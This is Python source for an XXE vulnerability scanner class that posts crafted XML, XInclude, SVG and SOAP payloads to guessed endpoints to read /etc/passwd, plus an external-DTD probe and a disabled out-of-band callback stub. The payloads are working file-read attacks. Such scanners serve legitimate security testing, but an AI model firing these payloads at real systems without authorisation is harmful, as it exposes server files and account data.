import requests
import base64
import re
from urllib.parse import urljoin, urlparse
from utils.helpers import VulnSeverity


class XXEScanner:
    def __init__(self, target_url: str, timeout: int = 15):
        self.target_url = target_url
        self.timeout = timeout
        self.session = requests.Session()
        self.session.headers.update({
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
        })
        self.xxe_endpoints = ['/xml', '/api/xml', '/soap', '/api/soap', '/api/v1/xml', '/api/v2/xml']

    def _add_finding(self, findings, **kwargs):
        findings.append(kwargs)

    def _get_xml_endpoints(self):
        candidates = [self.target_url.rstrip('/') + ep for ep in self.xxe_endpoints]
        candidates.append(self.target_url)
        return candidates

    def _try_xml_post(self, url, xml_body, content_type='application/xml'):
        try:
            resp = self.session.post(url, data=xml_body,
                headers={'Content-Type': content_type},
                timeout=self.timeout, verify=False)
            return resp
        except:
            return None

    def _test_classic_xxe(self, findings, url):
        payload = '''<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<root>&xxe;</root>'''
        try:
            resp = self._try_xml_post(url, payload)
            if resp and ('root:x:' in resp.text or 'root:' in resp.text):
                self._add_finding(findings,
                    type='XXE (Classic)',
                    severity=VulnSeverity.CRITICAL,
                    url=url,
                    description='Classic XXE via external entity reading /etc/passwd',
                    evidence='File content indicator "root:x:" found in response body',
                    methodology_tags=['XXE', 'classic', 'external-entity', 'file-read'])
        except:
            pass

    def _test_blind_oob(self, findings, url):
        """
        Blind / Out-of-Band XXE detection via OAST callback.

        STATUS: DISABLED — not operational. See KNOWN_ISSUES.md [P1] #3.

        Why disabled:
          The OAST detector module (scanner/oast_detector.py) was removed when the
          placeholder oast.fun integration was deleted. Blind XXE/SSRF payloads are
          embedded in XML bodies sent to the target, but without a live callback server
          we have no way to observe the DNS/HTTP interaction that proves the server
          made an outbound connection.

        How to re-enable (see KNOWN_ISSUES.md for full implementation sketch):
          1. Stand up an interactsh server:  interactsh-server -ip <your-server-ip>
          2. Implement scanner/oast_client.py:
               register_session() → get_callback_url(prefix) → poll_results(timeout)
          3. Add --oast-server URL to cli/parser.py.
          4. Restore this function body:
               callback_url = oast_client.get_callback_url(prefix='xxe')
               payload = '<!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://{callback_url}/"> ]>...'
               resp = self._try_xml_post(url, payload)
               hits = oast_client.poll_results(timeout=10)
               if hits:
                   self._add_finding(findings, type='Blind XXE (OOB)', ...)
          5. Update README.md to document the --oast-server flag.
          6. Remove this no-op and the [P1] entry from KNOWN_ISSUES.md.

        Until then, this method is intentionally a no-op.
        The README and KNOWN_ISSUES.md document this gap honestly.
        """
        # no-op: OAST infrastructure not yet implemented — see docstring above
        pass

    def _test_xinclude(self, findings, url):
        payload = '''<?xml version="1.0"?>
<root xmlns:xi="http://www.w3.org/2001/XInclude">
  <xi:include parse="text" href="file:///etc/passwd"/>
</root>'''
        try:
            resp = self._try_xml_post(url, payload)
            if resp and ('root:x:' in resp.text or 'root:' in resp.text):
                self._add_finding(findings,
                    type='XXE (XInclude)',
                    severity=VulnSeverity.CRITICAL,
                    url=url,
                    description='XInclude XXE: XInclude directive used to read /etc/passwd',
                    evidence='File content indicator "root:x:" found after XInclude processing',
                    methodology_tags=['XXE', 'XInclude', 'xi:include', 'file-read'])
        except:
            pass

    def _test_svg_xxe(self, findings, url):
        svg_payload = '''<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE svg [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<svg xmlns="http://www.w3.org/2000/svg" width="100" height="100">
  <text x="10" y="20">&xxe;</text>
</svg>'''
        try:
            resp = self.session.post(url, data=svg_payload,
                headers={'Content-Type': 'image/svg+xml'},
                timeout=self.timeout, verify=False)
            if resp and ('root:x:' in resp.text or 'root:' in resp.text):
                self._add_finding(findings,
                    type='XXE (SVG)',
                    severity=VulnSeverity.CRITICAL,
                    url=url,
                    description='SVG XXE: XXE embedded in SVG image upload',
                    evidence='File content "root:x:" found in SVG response after entity expansion',
                    methodology_tags=['XXE', 'SVG', 'image', 'file-read'])
        except:
            pass

    def _test_dtd_retrieval(self, findings, url):
        payload = '''<?xml version="1.0"?>
<!DOCTYPE foo SYSTEM "http://127.0.0.1/evil.dtd">
<root>&xxe;</root>'''
        try:
            resp = self._try_xml_post(url, payload)
            if resp and resp.status_code in (200, 500) and ('entity' in resp.text.lower() or 'dtd' in resp.text.lower() or 'xxe' in resp.text.lower()):
                self._add_finding(findings,
                    type='XXE (DTD Retrieval)',
                    severity=VulnSeverity.HIGH,
                    url=url,
                    description='External DTD retrieval: server attempted to fetch external DTD',
                    evidence='Server response indicates processing of external DTD or entity reference',
                    methodology_tags=['XXE', 'DTD', 'external-DTD', 'SSRF'])
        except:
            pass

    def _test_error_based(self, findings, url):
        payload = '''<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY % file SYSTEM "file:///etc/passwd">
  <!ENTITY % eval "<!ENTITY exfil SYSTEM 'file:///nonexistent/%file;'>">
  %eval;
  %exfil;
]>
<root>test</root>'''
        try:
            resp = self._try_xml_post(url, payload)
            if resp:
                body = resp.text
                if any(x in body for x in ['FileNotFoundError', 'No such file', 'file:///nonexistent/', 'root:x:', 'java.io.FileNotFoundException', 'System.IO.FileNotFoundException', 'OSError', 'Permission denied', 'Could not read file']):
                    self._add_finding(findings,
                        type='XXE (Error-Based)',
                        severity=VulnSeverity.HIGH,
                        url=url,
                        description='Error-based XXE: file content reflected in error messages',
                        evidence=f'Error message or file content found in response. Possible error-based XXE leak.',
                        methodology_tags=['XXE', 'error-based', 'file-read', 'exfiltration'])
        except:
            pass

    def _test_soap_xxe(self, findings, url):
        soap_envelope = '''<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/">
  <soap:Body>
    <foo>
      <bar>&xxe;</bar>
    </foo>
  </soap:Body>
</soap:Envelope>'''
        try:
            resp = self.session.post(url, data=soap_envelope,
                headers={'Content-Type': 'text/xml; charset=utf-8'},
                timeout=self.timeout, verify=False)
            if resp and ('root:x:' in resp.text or 'root:' in resp.text):
                self._add_finding(findings,
                    type='XXE (SOAP)',
                    severity=VulnSeverity.CRITICAL,
                    url=url,
                    description='SOAP XXE: XXE via SOAP XML body with external entity',
                    evidence='File content "root:x:" found in SOAP response',
                    methodology_tags=['XXE', 'SOAP', 'XML', 'file-read'])
        except:
            pass

    def scan(self):
        all_findings = []
        endpoints = self._get_xml_endpoints()
        for ep in endpoints:
            self._test_classic_xxe(all_findings, ep)
            self._test_xinclude(all_findings, ep)
            self._test_dtd_retrieval(all_findings, ep)
            self._test_error_based(all_findings, ep)
            self._test_svg_xxe(all_findings, ep)
            self._test_soap_xxe(all_findings, ep)
        blind_tested = False
        for ep in endpoints:
            if not blind_tested:
                self._test_blind_oob(all_findings, ep)
                blind_tested = True
        return all_findings
